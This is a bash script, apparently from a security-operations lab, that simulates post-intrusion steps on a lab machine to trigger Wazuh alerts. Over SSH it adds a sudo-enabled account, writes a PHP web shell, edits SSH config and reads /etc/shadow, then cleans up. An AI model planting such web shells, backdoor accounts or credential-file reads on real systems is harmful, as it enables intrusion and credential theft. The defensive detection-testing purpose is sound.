#!/usr/bin/env bash
# Simule ce que fait un attaquant qui est deja entre : nouveau compte, droits, porte derobee web, SSH modifie.
# Attendu dans Wazuh : creation d'utilisateur (5902), sudo (5402), controle d'integrite des fichiers (550-554), shell web.
# Utilise la cle SSH du labo (acces administrateur de l'etudiant, pas une faille).
set -euo pipefail
CIBLE="${1:-192.168.56.21}"
CLE="${2:-$(dirname "$0")/../.cle/soc_ed25519}"
case "$CIBLE" in 192.168.56.*) ;; *) echo "Refus : la cible doit etre dans le reseau du labo 192.168.56.0/24."; exit 1;; esac
# Depuis WSL, une cle posee sur le disque Windows est jugee "trop ouverte" : on en fait une copie protegee.
CLE_TMP="$(mktemp)"; trap 'rm -f "$CLE_TMP"' EXIT
cp "$CLE" "$CLE_TMP"; chmod 600 "$CLE_TMP"
ssh -i "$CLE_TMP" -o BatchMode=yes -o StrictHostKeyChecking=accept-new "alexandre@$CIBLE" 'bash -s' <<'FIN'
set -x
sudo useradd -m -s /bin/bash support-tmp
sudo usermod -aG sudo support-tmp
echo '<?php system($_GET["c"]); ?>' | sudo tee /var/www/html/shell.php >/dev/null
echo '# modification suspecte' | sudo tee -a /etc/ssh/sshd_config.d/99-test.conf >/dev/null
sudo cat /etc/shadow >/dev/null
sleep 2
sudo userdel -r support-tmp
sudo rm -f /var/www/html/shell.php /etc/ssh/sshd_config.d/99-test.conf
FIN
